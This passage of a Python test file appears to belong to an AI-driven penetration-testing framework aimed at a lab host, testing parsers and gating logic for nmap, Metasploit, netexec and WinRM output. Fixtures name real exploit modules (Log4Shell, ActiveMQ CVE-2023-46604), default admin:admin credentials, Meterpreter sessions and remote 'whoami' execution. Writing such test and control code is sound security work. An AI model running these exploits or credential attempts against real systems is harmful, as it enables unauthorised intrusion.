            ServiceFinding(host="192.168.78.130", port=5672, protocol="tcp", state="open", service="amqp", source="nmap_xml"),
        ]
    )
    state.observations.append(
        ToolObservation(
            tool_id="nmap_scan",
            status="success",
            summary="full tcp discovery",
            request_arguments={"target": "192.168.78.130", "scan_profile": "full_tcp"},
        )
    )

    rows = work_order_rows(state, max_items=20)
    candidates = _attack_surface_branch_candidates(state)

    assert not any(order["kind"] == "hypothesis_synthesis" and order["port"] in {1883, 5672} for order in rows)
    assert candidates == []


def test_log4shell_high_confidence_hypothesis_is_operator_selectable_without_channel_proof() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="validation",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="CVE-2021-44228",
            target="192.168.78.130",
            service="tcp:8080",
            title="Log4Shell lab marker",
            cve="CVE-2021-44228",
            status="hypothesis",
            evidence=["HTTP response body: log4shell lab ok"],
        )
    )
    state.observations.append(
        ToolObservation(
            tool_id="nmap_scan",
            status="success",
            summary="full tcp discovery",
            request_arguments={"target": "192.168.78.130", "scan_profile": "full_tcp"},
        )
    )

    candidates = _attack_surface_branch_candidates(state)

    log4j = next(item for item in candidates if item.get("cve") == "CVE-2021-44228" and item.get("service") == "tcp:8080")
    assert log4j["source"] == "hypothesis_cve_hint"
    assert log4j["status"] == "validation_ready"


def test_log4shell_candidate_is_not_hidden_by_activemq_console_candidate() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=61616,
            protocol="tcp",
            state="open",
            service="apachemq",
            product="ActiveMQ OpenWire transport",
            version="5.18.2",
            banner="ActiveMQ OpenWire transport 5.18.2",
        )
    )
    state.hypotheses.extend(
        [
            VulnerabilityHypothesis(
                id="CVE-2021-44228",
                target="192.168.78.130",
                service="tcp:8080",
                title="Log4Shell lab marker",
                cve="CVE-2021-44228",
                status="hypothesis",
                evidence=["HTTP 200 body: 'log4shell lab ok'"],
            ),
            VulnerabilityHypothesis(
                id="Apache ActiveMQ default admin credentials enabled",
                target="192.168.78.130",
                service="http:8161",
                title="Apache ActiveMQ default admin credentials enabled",
                status="validation_evidence_seen",
                evidence=["HTTP/1.1 200 OK after authenticated request with admin credentials"],
            ),
        ]
    )

    candidates = _attack_surface_branch_candidates(state)

    assert any(item.get("cve") == "CVE-2023-46604" and item.get("service") == "tcp:61616" for item in candidates)
    assert any(item.get("cve") == "CVE-2021-44228" and item.get("service") == "tcp:8080" for item in candidates)
    assert any(item.get("service") == "http:8161" for item in candidates)


def test_generic_nmap_http_proxy_keeps_http_fingerprint_work_order_open() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="service_enumeration",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=8080,
            protocol="tcp",
            state="open",
            service="http-proxy",
            source="rustscan_fast_ports",
        )
    )
    state.observations.extend(
        [
            ToolObservation(
                tool_id="nmap_scan",
                status="success",
                summary="full tcp discovery",
                request_arguments={"target": "192.168.78.130", "scan_profile": "full_tcp"},
            ),
            ToolObservation(
                tool_id="nmap_scan",
                status="success",
                summary="8080/tcp open  http-proxy  syn-ack ttl 128",
                request_arguments={
                    "target": "192.168.78.130",
                    "ports": ["8080"],
                    "scan_profile": "service_version",
                },
                parsed_findings=[
                    {
                        "type": "service",
                        "host": "192.168.78.130",
                        "port": 8080,
                        "protocol": "tcp",
                        "state": "open",
                        "service": "http-proxy",
                    }
                ],
            ),
        ]
    )

    pending = pending_discovery_work_orders(state, max_items=20)
    feedback = _mandatory_work_order_feedback(
        state,
        tool_id="curl_http_probe",
        arguments={"url": "http://192.168.78.130:8080/", "method": "GET"},
    )

    assert any(order.kind == "http_fingerprint" and order.port == 8080 for order in pending)
    assert feedback is None


def test_log4shell_scanner_positive_becomes_selectable_l3_candidate() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="validation",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=8080,
            protocol="tcp",
            state="open",
            service="http",
            product="JBoss Enterprise Application Platform",
            source="nmap_xml",
        )
    )
    state.observations.extend(
        [
            ToolObservation(
                tool_id="nmap_scan",
                status="success",
                summary="full tcp discovery",
                request_arguments={"target": "192.168.78.130", "scan_profile": "full_tcp"},
            ),
            ToolObservation(
                tool_id="curl_http_probe",
                status="success",
                summary="HTTP/1.1 200 OK",
                request_arguments={"url": "http://192.168.78.130:8080/"},
                parsed_findings=[
                    {
                        "type": "http_response",
                        "host": "192.168.78.130",
                        "port": 8080,
                        "status": 200,
                        "body_preview": "log4shell lab ok",
                    }
                ],
            ),
        ]
    )
    text = "[+] 192.168.78.130:8080 - Log4Shell found via / (header: X-Lab-Input)"
    findings = attach_request_context(
        parse_tool_output("metasploit_module_run", text, ""),
        tool_id="metasploit_module_run",
        arguments={
            "module": "auxiliary/scanner/http/log4shell_scanner",
            "target": "192.168.78.130",
            "rport": 8080,
        },
    )

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_module_run",
            command=("msfconsole", "-q"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
            request_arguments={
                "module": "auxiliary/scanner/http/log4shell_scanner",
                "target": "192.168.78.130",
                "rport": 8080,
            },
        ),
    )

    candidates = _attack_surface_branch_candidates(state)

    assert state.summary.l3_validation is True
    assert any(item.cve == "CVE-2021-44228" and item.status == "validated" for item in state.hypotheses)
    assert any(
        item.get("service") == "tcp:8080"
        and item.get("cve") == "CVE-2021-44228"
        and item.get("stage") == "l3_attack_surface"
        for item in candidates
    )


def test_log4shell_hypothesis_validation_order_uses_specific_scanner() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="validation",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="log4shell",
            target="192.168.78.130",
            service="tcp:8080",
            title="Apache Log4j2 JNDI RCE",
            cve="CVE-2021-44228",
            status="hypothesis",
            evidence=["JBoss Java web endpoint logs headers"],
        )
    )

    rows = work_order_rows(state, max_items=20)
    validation_order = next(order for order in rows if order["kind"] == "hypothesis_validation" and order["port"] == 8080)

    assert "metasploit_module_run" in validation_order["suggested_tools"]
    scanner_call = next(item for item in validation_order["suggested_arguments"] if item["tool_id"] == "metasploit_module_run")
    assert scanner_call["arguments"]["module"] == "auxiliary/scanner/http/log4shell_scanner"
    assert scanner_call["arguments"]["target"] == "192.168.78.130"
    assert scanner_call["arguments"]["rport"] == 8080
    assert scanner_call["arguments"]["run_action"] == "run"


def test_host_discovery_parsers_emit_candidates() -> None:
    arp = parse_host_discovery("192.168.78.130\t00:0c:29:a8:8c:bd\tVMware\n", source="arp_scan_discovery")
    fping = parse_host_discovery("192.168.78.131 is alive\n", source="fping_sweep")

    assert arp[0]["type"] == "target_candidate"
    assert arp[0]["host"] == "192.168.78.130"
    assert arp[0]["mac"] == "00:0c:29:a8:8c:bd"
    assert fping[0]["host"] == "192.168.78.131"


def test_local_tool_parser_prefers_json_structure() -> None:
    findings = parse_local_tool('{"type":"local_file_list","entries":[{"name":"report.md"}]}', source="local_file_list")

    assert findings[0]["type"] == "local_file_list"
    assert findings[0]["source"] == "local_file_list"


def test_parse_credential_candidate_result_extracts_ids() -> None:
    findings = parse_credential_candidates(
        '{"type":"credential_candidate_result","service":"smb","candidates":[{"credential_id":"smb_anonymous"},{"credential_id":"windows_admin_admin"}]}'
    )

    assert findings[0]["type"] == "credential_candidate_result"
    assert findings[0]["candidate_count"] == 2
    assert findings[0]["credential_ids"] == ["smb_anonymous", "windows_admin_admin"]


def test_parse_http_and_windows_fingerprints_from_realistic_fixtures() -> None:
    curl_text = Path("tests/fixtures/curl_active_mq_8161_401.txt").read_text(encoding="utf-8")
    whatweb_text = Path("tests/fixtures/whatweb_iis_activemq.txt").read_text(encoding="utf-8")
    smbclient_text = Path("tests/fixtures/smbclient_access_denied.txt").read_text(encoding="utf-8")
    enum4linux_text = Path("tests/fixtures/enum4linux_sample.txt").read_text(encoding="utf-8")
    netexec_text = Path("tests/fixtures/netexec_smb_sample.txt").read_text(encoding="utf-8")

    curl = parse_curl_headers(curl_text)
    whatweb = parse_whatweb(whatweb_text)
    smbclient = parse_smbclient(smbclient_text)
    enum4linux = parse_enum4linux(enum4linux_text)
    netexec = parse_netexec(netexec_text)

    assert curl[0]["auth_realm"] == "ActiveMQRealm"
    assert curl[0]["auth_scheme"].lower() == "basic"
    assert whatweb[0]["product"] == "Microsoft IIS"
    assert whatweb[0]["status_code"] == 200
    assert parse_smbclient(smbclient_text) == []
    assert any(item.get("anonymous_login") for item in parse_smbclient(enum4linux_text))
    assert any(item.get("share_name") == "ADMIN$" for item in parse_smbclient(enum4linux_text))
    assert any(item.get("share_name") == "C$" for item in enum4linux)
    assert netexec[0]["host"] == "192.168.78.130"
    assert netexec[0]["smb_signing"] == "True"


def test_parse_curl_http_probe_preserves_short_text_body_preview() -> None:
    findings = parse_tool_output(
        "curl_http_probe",
        "HTTP/1.1 200 OK\nContent-type: text/plain; charset=utf-8\nContent-length: 24\n\nlog4shell lab ok\npath=/\n",
        "",
    )

    response = next(item for item in findings if item.get("type") == "http_response")
    assert response["body_preview"] == "log4shell lab ok\npath=/"


def test_httpx_request_argument_alone_does_not_satisfy_missing_8080_http_fingerprint() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
    )
    state.services.append(
        ServiceFinding(
            host="192.168.78.130",
            port=8080,
            protocol="tcp",
            state="open",
            service="http-proxy",
            product="",
            source="nmap",
        )
    )
    state.observations.extend(
        [
            ToolObservation(
                tool_id="nmap_scan",
                status="success",
                summary="full tcp discovery",
                request_arguments={"target": "192.168.78.130", "scan_profile": "full_tcp"},
            ),
            ToolObservation(
                tool_id="httpx_probe",
                status="success",
                summary='{"port":"80","url":"http://192.168.78.130/","webserver":"Microsoft-IIS/10.0"}',
                request_arguments={
                    "urls_or_hosts": [
                        "http://192.168.78.130/",
                        "http://192.168.78.130:8080/",
                    ]
                },
                parsed_findings=[
                    {
                        "type": "httpx_probe",
                        "port": "80",
                        "url": "http://192.168.78.130/",
                        "host": "192.168.78.130",
                        "webserver": "Microsoft-IIS/10.0",
                    }
                ],
            ),
        ]
    )

    blocked = _mandatory_work_order_feedback(
        state,
        tool_id="metasploit_exploit",
        arguments={"target": "192.168.78.130", "rport": 61616, "module": "exploit/multi/misc/apache_activemq_rce_cve_2023_46604"},
    )
    allowed = _mandatory_work_order_feedback(
        state,
        tool_id="curl_http_probe",
        arguments={"url": "http://192.168.78.130:8080/", "method": "GET"},
    )

    assert blocked is not None
    assert any(order["kind"] == "http_fingerprint" and order["port"] == 8080 for order in blocked["pending_work_orders"])
    assert allowed is None


def test_mandatory_work_order_allows_extra_http_body_probe_when_other_port_pending() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="service_enumeration",
    )
    state.services.extend(
        [
            ServiceFinding(
                host="192.168.78.130",
                port=8080,
                protocol="tcp",
                state="open",
                service="http",
                product="JBoss Enterprise Application Platform",
                source="nmap_xml",
            ),
            ServiceFinding(
                host="192.168.78.130",
                port=61614,
                protocol="tcp",
                state="open",
                service="http",
                source="nmap_xml",
            ),
        ]
    )
    state.observations.append(
        ToolObservation(
            tool_id="nmap_scan",
            status="success",
            summary="full tcp discovery",
            request_arguments={"target": "192.168.78.130", "scan_profile": "full_tcp"},
        )
    )
    pending = pending_discovery_work_orders(state, max_items=8)
    assert any(order.kind == "http_fingerprint" and order.port == 61614 for order in pending)

    allowed_body_probe = _mandatory_work_order_feedback(
        state,
        tool_id="curl_http_probe",
        arguments={"url": "http://192.168.78.130:8080/", "method": "GET"},
    )
    blocked_validation = _mandatory_work_order_feedback(
        state,
        tool_id="metasploit_module_search",
        arguments={"query": "CVE-2023-46604 activemq"},
    )

    assert allowed_body_probe is None
    assert blocked_validation is not None


def test_mandatory_work_order_allows_matching_l3_validation_when_other_port_pending() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="vulnerability_hypothesis",
    )
    state.services.extend(
        [
            ServiceFinding(
                host="192.168.78.130",
                port=61616,
                protocol="tcp",
                state="open",
                service="apachemq",
                product="ActiveMQ OpenWire transport",
                version="5.18.2",
                source="nmap_xml",
            ),
            ServiceFinding(
                host="192.168.78.130",
                port=61614,
                protocol="tcp",
                state="open",
                service="http",
                source="nmap_xml",
            ),
        ]
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="CVE-2023-46604",
            target="192.168.78.130",
            service="tcp:61616",
            title="CVE-2023-46604 on Apache ActiveMQ OpenWire 5.18.2",
            cve="CVE-2023-46604",
            status="hypothesis",
            evidence=["ActiveMQ OpenWire transport version 5.18.2"],
        )
    )
    state.observations.append(
        ToolObservation(
            tool_id="nmap_scan",
            status="success",
            summary="full tcp discovery",
            request_arguments={"target": "192.168.78.130", "scan_profile": "full_tcp"},
        )
    )
    assert any(order.kind == "http_fingerprint" and order.port == 61614 for order in pending_discovery_work_orders(state, max_items=8))

    allowed_search = _mandatory_work_order_feedback(
        state,
        tool_id="metasploit_module_search",
        arguments={"query": "CVE-2023-46604 activemq"},
    )
    allowed_check = _mandatory_work_order_feedback(
        state,
        tool_id="metasploit_check",
        arguments={"module": "exploit/multi/misc/apache_activemq_rce_cve_2023_46604", "rhost": "192.168.78.130", "rport": 61616},
    )
    blocked_exploit = _mandatory_work_order_feedback(
        state,
        tool_id="metasploit_exploit",
        arguments={"module": "exploit/multi/misc/apache_activemq_rce_cve_2023_46604", "rhost": "192.168.78.130", "rport": 61616},
    )

    assert allowed_search is None
    assert allowed_check is None
    assert blocked_exploit is not None


def test_parse_httpx_empty_output_returns_empty_probe_marker() -> None:
    fixture = Path("tests/fixtures/httpx_empty.txt").read_text(encoding="utf-8")
    findings = parse_tool_output("httpx_probe", fixture, "")
    assert findings == [{"type": "httpx_probe", "status": "empty", "raw": ""}]


def test_generic_parser_marks_non_structured_output_for_model_extraction() -> None:
    output = "\n".join(
        [
            "Interesting banner line from a newly registered tool.",
            "Second line has useful human-readable evidence but no known parser.",
            "Third line should stay in raw evidence and be summarized for later extraction.",
        ]
    )

    findings = parse_tool_output("new_template_tool", output, "", parser_name="generic_command_summary")

    candidate = findings[-1]
    assert candidate["type"] == "llm_structured_extraction_candidate"
    assert candidate["source"] == "new_template_tool"
    assert candidate["needs_model_extraction"] is True
    assert candidate["raw_line_count"] == 3
    assert "newly registered tool" in candidate["summary_preview"]


def test_observer_records_generic_extraction_candidate_without_success_level_side_effects() -> None:
    state = RunState(
        run_id="test",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    output = ToolOutput(
        tool_id="new_template_tool",
        command=("new-template-tool",),
        status="success",
        returncode=0,
        stdout="",
        stderr="",
        started_at="start",
        ended_at="end",
        parsed_findings=(
            {
                "type": "llm_structured_extraction_candidate",
                "source": "new_template_tool",
                "needs_model_extraction": True,
                "raw_line_count": 2,
                "summary_preview": "unstructured signal from a generic tool",
            },
        ),
        summary="generic output",
    )

    observe_tool_output(state, output)

    assert state.summary.l2_hypothesis is False
    assert state.summary.l3_validation is False
    assert state.summary.l4_control is False
    assert any("new_template_tool produced 2 non-structured line" in note for note in state.summary.notes)
    assert any("unstructured signal from a generic tool" in note for note in state.summary.notes)


def test_parse_smbclient_access_denied_stays_empty() -> None:
    fixture = Path("tests/fixtures/smbclient_access_denied.txt").read_text(encoding="utf-8")
    findings = parse_smbclient(fixture)
    assert findings == []


def test_metasploit_session_parser_extracts_session_type() -> None:
    findings = parse_metasploit_exploit("[*] Meterpreter session 3 opened (1.1.1.1:4444 -> 2.2.2.2:49152)\n")

    assert findings[0]["type"] == "metasploit_session"
    assert findings[0]["status"] == "opened"
    assert findings[0]["session_id"] == "3"
    assert findings[0]["session_type"] == "meterpreter"


def test_metasploit_session_list_detail_block_marks_active_session() -> None:
    text = """
Name:
        Type: meterpreter windows
        Info: Administrator @ WIN-TARGET-01
      Tunnel: 192.168.78.129:4444 -> 192.168.78.130:51018 (192.168.78.130)
         Via: exploit/multi/http/log4shell_header_injection
"""
    findings = parse_metasploit_exploit(text)

    assert findings[0]["type"] == "metasploit_session"
    assert findings[0]["status"] == "active"
    assert findings[0]["session_type"] == "meterpreter"
    assert findings[0]["target"] == "192.168.78.130"
    assert "WIN-TARGET-01" in findings[0]["info"]


def test_metasploit_local_server_stopped_is_not_target_impact() -> None:
    findings = parse_metasploit_exploit(
        """
[*] Started reverse TCP handler on 192.168.78.129:4444
[*] Metasploit local handler/server stopped (tool lifecycle; not target impact evidence by itself).
Exploit completed, but no session was created.
"""
    )

    assert findings[0]["type"] == "metasploit_session"
    assert findings[0]["status"] == "no_session"
    assert findings[0]["local_handler_lifecycle"] is True
    assert findings[0]["impact_observed"] is False


def test_observer_does_not_count_check_positive_as_l4_control() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="CVE-2023-46604",
            target="192.168.78.130",
            service="activemq",
            title="ActiveMQ RCE",
            cve="CVE-2023-46604",
            severity="critical",
        )
    )

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_check",
            command=("msfconsole",),
            status="success",
            returncode=0,
            stdout="The target appears to be vulnerable. CVE-2023-46604",
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(parse_metasploit_check("The target appears to be vulnerable. CVE-2023-46604")),
            summary="The target appears to be vulnerable. CVE-2023-46604",
        ),
    )

    assert state.summary.l3_validation is True
    assert state.summary.l4_control is False
    assert state.summary.l5_impact is False


def test_metasploit_opened_session_counts_as_l4_even_when_tool_times_out() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_exploit",
            command=("msfconsole",),
            status="failed",
            returncode=1,
            stdout="[*] Meterpreter session 1 opened (192.168.78.129:4444 -> 192.168.78.130:51018)",
            stderr="Metasploit RPC console timed out after 900s",
            started_at="start",
            ended_at="end",
            parsed_findings=(
                {
                    "type": "metasploit_session",
                    "status": "opened",
                    "session_id": "1",
                    "session_type": "meterpreter",
                    "target": "192.168.78.130",
                    "host": "192.168.78.130",
                    "service": "tcp:8080",
                },
            ),
            summary="Meterpreter session 1 opened before RPC timeout",
        ),
    )

    assert state.summary.l4_control is True
    assert "L4 control achieved" in state.summary.notes


def test_metasploit_session_list_detail_marks_command_primitive_and_l4() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    text = """
Name:
        Type: meterpreter windows
        Info: Administrator @ WIN-TARGET-01
      Tunnel: 192.168.78.129:4444 -> 192.168.78.130:51018 (192.168.78.130)
         Via: exploit/multi/http/log4shell_header_injection
"""
    findings = parse_metasploit_exploit(text)

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_session_list",
            command=("msfconsole",),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert state.summary.command_primitive is True
    assert state.summary.l4_control is True
    assert state.summary.l5_impact is False


def test_metasploit_session_list_conflicting_target_is_not_promoted() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="10.134.86.38"),
        selected_target="10.134.86.38",
        attack_surface_focus={
            "service": "tcp:8080",
            "cve": "CVE-2021-44228",
            "title": "Log4Shell on port 8080",
        },
        attack_surface_selection_confirmed=True,
    )
    text = """
Name:
        Type: meterpreter windows
        Info: Administrator @ WIN-TARGET-53
      Tunnel: 192.168.78.129:4444 -> 10.134.86.53:51018 (10.134.86.53)
         Via: exploit/multi/http/log4shell_header_injection
"""
    findings = parse_metasploit_exploit(text)

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_session_list",
            command=("msfconsole",),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert state.summary.command_primitive is False
    assert state.summary.l4_control is False
    assert any("observed target 10.134.86.53" in note for note in state.summary.notes)


def test_metasploit_session_action_active_and_command_output_mark_l4_control() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_session_action",
            command=("msfconsole",),
            status="success",
            returncode=0,
            stdout="[*] Running 'whoami' on meterpreter session 1 (192.168.78.130)\nwin-target-01\\administrator",
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=(
                {
                    "type": "metasploit_session",
                    "status": "active_session",
                    "summary": "Meterpreter session 1 on 192.168.78.130 as win-target-01\\administrator",
                    "evidence": [
                        "[*] Running 'whoami' on meterpreter session 1 (192.168.78.130)\nwin-target-01\\administrator"
                    ],
                    "target": "192.168.78.130",
                    "host": "192.168.78.130",
                    "tool_id": "metasploit_session_action",
                },
                {
                    "type": "target_command_result",
                    "status": "command_executed",
                    "summary": "meterpreter session 1 executed whoami as win-target-01\\administrator",
                    "evidence": ["win-target-01\\administrator"],
                    "target": "192.168.78.130",
                    "host": "192.168.78.130",
                    "tool_id": "metasploit_session_action",
                    "source": "llm_tool_output_analyst",
                },
            ),
            summary="whoami returned win-target-01\\administrator",
        ),
    )

    assert state.summary.command_primitive is True
    assert state.summary.l4_control is True
    assert state.summary.l5_impact is False


def test_session_action_validation_result_is_not_static_rejected_by_focus() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    state.attack_surface_focus = {
        "service": "tcp:8080",
        "cve": "CVE-2021-44228",
        "title": "Log4Shell on port 8080",
    }

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="metasploit_session_action",
            command=("msfconsole",),
            status="success",
            returncode=0,
            stdout="[*] Running 'hostname' on meterpreter session 1 (192.168.78.130)\nWIN-TARGET-01",
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=(
                {
                    "type": "validation_result",
                    "status": "confirmed",
                    "cve": "CVE-2023-46604",
                    "service": "tcp:61616",
                    "target": "192.168.78.130",
                    "host": "192.168.78.130",
                    "tool_id": "metasploit_session_action",
                    "summary": "Erroneously attributed session output to ActiveMQ",
                },
            ),
            summary="hostname returned WIN-TARGET-01",
        ),
    )

    assert any(hypothesis.cve == "CVE-2023-46604" for hypothesis in state.hypotheses)
    assert not any("conflicts with operator-selected attack-surface focus" in note for note in state.summary.notes)


def test_windows_access_check_auth_only_is_l3_not_l4_control() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    findings = parse_tool_output(
        "xfreerdp_connect_check",
        "[10:10:10:000] [1234:1235] [INFO][com.freerdp.core] - Authentication only, exit status 0\n",
        "",
    )

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="xfreerdp_connect_check",
            command=("xfreerdp3",),
            status="success",
            returncode=0,
            stdout="Authentication only, exit status 0",
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary="Authentication only, exit status 0",
        ),
    )

    assert state.summary.l3_validation is True
    assert state.summary.l4_control is False


def test_target_shell_command_whoami_marks_l4_control() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    text = "netexec winrm 192.168.78.130 -u admin -p [REDACTED] -x whoami\nWINRM 192.168.78.130 5985 Pwn3d!\nlabhost\\admin\n"
    findings = parse_tool_output("target_shell_command", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="target_shell_command",
            command=("netexec", "winrm", "192.168.78.130", "-x", "whoami"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert state.summary.l3_validation is True
    assert state.summary.l4_control is True
    assert state.summary.l5_impact is False


def test_netexec_winrm_command_output_marks_l4_control() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    text = """
WINRM 192.168.78.130 5985 WIN-TARGET-01 [+] WIN-TARGET-01\\Administrator:admin (Pwn3d!)
WINRM 192.168.78.130 5985 WIN-TARGET-01 Executed command: whoami
win-target-01\\administrator
"""
    findings = parse_tool_output("netexec_protocol_enum", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="netexec_protocol_enum",
            command=("netexec", "winrm", "192.168.78.130", "-x", "whoami"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "access_check" and item.get("control_evidence") for item in findings)
    assert state.summary.l3_validation is True
    assert state.summary.command_primitive is True
    assert state.summary.l4_control is True


def test_netexec_winrm_command_output_is_not_static_rejected_by_log4j_focus() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
        phase="rce_confirmation",
        attack_surface_focus={
            "service": "tcp:8080",
            "cve": "CVE-2021-44228",
            "title": "Intentional Log4Shell lab marker on HTTP 8080",
        },
        attack_surface_selection_confirmed=True,
    )
    state.summary.l3_validation = True
    state.control_proof_attempts.append(
        ControlProofAttempt(
            id="log4j-proof",
            target="192.168.78.130",
            service="tcp:8080",
            cve="CVE-2021-44228",
            status="active",
        )
    )
    text = """
WINRM 192.168.78.130 5985 WIN-TARGET-01 [+] WIN-TARGET-01\\Administrator:admin (Pwn3d!)
WINRM 192.168.78.130 5985 WIN-TARGET-01 Executed command: whoami
win-target-01\\administrator
"""
    findings = parse_tool_output("netexec_protocol_enum", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="netexec_protocol_enum",
            command=("netexec", "winrm", "192.168.78.130", "-x", "whoami"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert state.summary.command_primitive is True
    assert state.summary.l4_control is False
    assert state.control_proof_attempts[0].status == "active"
    assert not any("Out-of-focus access evidence" in note for note in state.summary.notes)


def test_evil_winrm_adapter_netexec_command_output_marks_l4_control() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    text = """
WINRM 192.168.78.130 5985 WIN-TARGET-01 [+] WIN-TARGET-01\\Administrator:admin (Pwn3d!)
WINRM 192.168.78.130 5985 WIN-TARGET-01 Executed command: whoami
win-target-01\\administrator
"""
    findings = parse_tool_output("evil_winrm_connect_check", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="evil_winrm_connect_check",
            command=("netexec", "winrm", "192.168.78.130", "-x", "whoami"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "access_check" and item.get("control_evidence") for item in findings)
    assert state.summary.l3_validation is True
    assert state.summary.l4_control is True


def test_netexec_auth_failure_is_not_l3_attack_surface() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    state.hypotheses.append(
        VulnerabilityHypothesis(
            id="H-smb-auth",
            target="192.168.78.130",
            service="smb",
            title="SMB credential path may provide control",
            status="hypothesis",
        )
    )
    text = "SMB 192.168.78.130 445 WIN-TARGET [-] WIN-TARGET\\admin:admin STATUS_LOGON_FAILURE"
    findings = parse_tool_output("netexec_protocol_enum", text, "")

    observe_tool_output(
        state,
        ToolOutput(
            tool_id="netexec_protocol_enum",
            command=("netexec", "smb", "192.168.78.130"),
            status="success",
            returncode=0,
            stdout=text,
            stderr="",
            started_at="start",
            ended_at="end",
            parsed_findings=tuple(findings),
            summary=text,
        ),
    )

    assert any(item.get("type") == "access_check" and item.get("validation_attempted") for item in findings)
    assert state.summary.l3_validation is False
    assert state.summary.l4_control is False
    assert state.hypotheses[0].status == "hypothesis"


def test_kali_bash_protocol_probe_attempt_does_not_mark_l3_validation() -> None:
    state = RunState(
        run_id="run",
        intent=RunIntent(mode="full_lab", target_input_type="direct_target", target="192.168.78.130"),
        selected_target="192.168.78.130",
    )
    state.hypotheses.append(
